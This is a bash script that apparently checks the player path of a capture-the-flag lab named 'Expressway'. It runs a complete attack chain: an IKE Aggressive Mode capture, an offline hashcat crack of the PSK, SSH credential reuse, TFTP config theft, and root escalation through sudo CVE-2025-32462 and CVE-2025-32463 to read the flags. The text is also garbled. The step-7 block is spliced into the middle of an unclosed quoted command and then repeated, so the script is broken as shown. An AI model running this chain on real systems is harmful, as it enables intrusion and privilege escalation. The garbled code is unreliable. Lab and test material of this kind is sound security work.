#!/usr/bin/env bash
set -Eeuo pipefail

TARGET="${TARGET_HOST:-expressway-target}"
EXPECTED_PSK="${EXPECTED_IKE_PSK:?EXPECTED_IKE_PSK is required}"
EXPECTED_USER="${EXPECTED_USER_FLAG:?EXPECTED_USER_FLAG is required}"
EXPECTED_ROOT="${EXPECTED_ROOT_FLAG:?EXPECTED_ROOT_FLAG is required}"
WORK="$(mktemp -d /tmp/expressway-player.XXXXXX)"
SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=5 -o ServerAliveInterval=5 -o ServerAliveCountMax=1 -o LogLevel=ERROR)

echo "[1/7] Capture the real IKEv1 Aggressive Mode exchange"
ike-scan -A --retry=2 --timeout=2000 --pskcrack="$WORK/ike.hash" "$TARGET" | tee "$WORK/ike-scan.txt"
grep -Fq 'ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)' "$WORK/ike-scan.txt"
grep -Fq '(XAUTH)' "$WORK/ike-scan.txt"
grep -Fq '(Dead Peer Detection v1.0)' "$WORK/ike-scan.txt"
test -s "$WORK/ike.hash"

echo "[2/7] Recover the PSK offline with Hashcat"
hashcat -m 5400 -a 0 "$WORK/ike.hash" /tests/wordlist.txt --force --quiet >/dev/null 2>&1
CRACKED="$(hashcat --show -m 5400 "$WORK/ike.hash" /tests/wordlist.txt --quiet 2>/dev/null | awk -F: 'NF > 1 {print $NF; exit}')"
test "$CRACKED" = "$EXPECTED_PSK"

echo "[3/7] Verify credential reuse and retrieve the User Flag"
REMOTE_UID="$(sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" 'id -u' 2>/dev/null)"
test "$REMOTE_UID" = "1001"
USER_VALUE="$(sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" 'cat /home/ike/user.txt' 2>/dev/null)"
test "$USER_VALUE" = "$EXPECTED_USER"

echo "[4/7] Retrieve the real Cisco configuration over TFTP"
tftp "$TARGET" -c get ciscortr.cfg
grep -Fq 'crypto isakmp policy 1' ciscortr.cfg
grep -Fq 'hostname expressway' ciscortr.cfg

echo "[5/7] Discover the host alias from the inactive Squid access log"
HOSTNAME_CLUE="$(sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" "grep -o 'offramp\.expressway\.htb' /var/log/squid/access.log.1 | head -n 1" 2>/dev/null)"
test "$HOSTNAME_CLUE" = "offramp.expressway.htb"

echo "[6/7] Verify CVE-2025-32462 with both vulnerable sudo binaries"
LOCAL_POLICY="$(sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" '/usr/bin/sudo -n -l' 2>&1 || true)"
REMOTE_POLICY="$(sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" "/usr/bin/sudo -n -l -h $HOSTNAME_CLUE" 2>&1)"
printf '%s\n' "Local sudo policy: $LOCAL_POLICY" "Offramp sudo policy: $REMOTE_POLICY"
if sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" '/usr/bin/sudo -n /usr/bin/id -u' >/dev/null 2>&1; then
    echo "Unexpected: sudo without a host override succeeded"
    exit 1
fi
sudo_login_shell() {
    local sudo_bin="$1"
    local command="$2"
    printf '%s\n' "$command" "exit" |
        timeout 45 sshpass -p "$CRACKED" ssh -tt "${SSH_OPTS[@]}" "ike@$TARGET" "$sudo_bin -h $HOSTNAME_CLUE -i" 2>/dev/null
}

HOST_ROOT_SESSION="$(sudo_login_shell /usr/bin/sudo 
echo "[7/7] Verify CVE-2025-32463 with sudo 1.9.17; 1.9.13p3 must remain unaffected"
base64 -w0 /tests/chroot-exploit.sh > "$WORK/chroot-exploit.b64"
sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" \
  "echo '$(cat "$WORK/chroot-exploit.b64")' | base64 -d > /tmp/expressway-chroot-exploit.sh && chmod 0755 /tmp/expressway-chroot-exploit.sh && /bin/bash /tmp/expressway-chroot-exploit.sh" \
  >"$WORK/chroot-result.txt" 2>&1
CHROOT_ROOT="$(sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" 'cat /tmp/expressway-root-proof' 2>/dev/null)"
test "$CHROOT_ROOT" = "$EXPECTED_ROOT"

echo "Expressway player-path validation: PASS"
id -u\ncat /root/root.txt')"
if ! printf '%s\n' "$HOST_ROOT_SESSION" | tr -d '\r' | grep -Fxq '0'; then
    echo "sudo 1.9.13p3 host-option login shell did not return UID 0"
    exit 1
fi
if ! printf '%s\n' "$HOST_ROOT_SESSION" | tr -d '\r' | grep -Fxq "$EXPECTED_ROOT"; then
    echo "sudo 1.9.13p3 host-option shell could not read the Root Flag"
    exit 1
fi

LOCAL_HOST_UID_OUTPUT="$(sudo_login_shell /usr/local/bin/sudo 'id -u')"
if ! printf '%s\n' "$LOCAL_HOST_UID_OUTPUT" | tr -d '\r' | grep -Fxq '0'; then
    echo "sudo 1.9.17 host-option login shell did not return UID 0"
    exit 1
fi

echo "[7/7] Verify CVE-2025-32463 with sudo 1.9.17; 1.9.13p3 must remain unaffected"
base64 -w0 /tests/chroot-exploit.sh > "$WORK/chroot-exploit.b64"
sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" \
  "echo '$(cat "$WORK/chroot-exploit.b64")' | base64 -d > /tmp/expressway-chroot-exploit.sh && chmod 0755 /tmp/expressway-chroot-exploit.sh && /bin/bash /tmp/expressway-chroot-exploit.sh" \
  >"$WORK/chroot-result.txt" 2>&1
CHROOT_ROOT="$(sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" 'cat /tmp/expressway-root-proof' 2>/dev/null)"
test "$CHROOT_ROOT" = "$EXPECTED_ROOT"

echo "Expressway player-path validation: PASS"
